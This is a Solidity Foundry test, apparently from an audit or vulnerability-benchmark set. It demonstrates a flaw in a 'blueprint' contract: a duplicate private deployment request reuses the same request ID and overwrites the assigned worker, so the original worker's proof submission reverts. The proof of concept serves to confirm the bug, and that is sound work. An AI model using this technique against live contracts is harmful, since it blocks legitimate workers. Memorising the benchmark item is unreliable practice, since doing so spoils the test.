// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        address worker1 = address(0xCAFE);
        address worker2 = address(0xBABE);
        bytes32 pid = keccak256("dup-private-project");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        vm.prank(user);
        bytes32 req1 = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, worker1, url1);

        bool secondOk;
        bytes32 req2;
        vm.prank(user);
        try blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, worker2, url2) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "duplicate private deployment request reverted; no overwrite/loss");
        assertEq(req2, req1, "hardcoded index 0 did not collide request IDs");

        // The second request overwrote the private worker, so worker1 can no longer finalize req1.
        vm.prank(worker1);
        vm.expectRevert();
        blueprint.submitProofOfDeployment(pid, req1, "proof");
    }
}
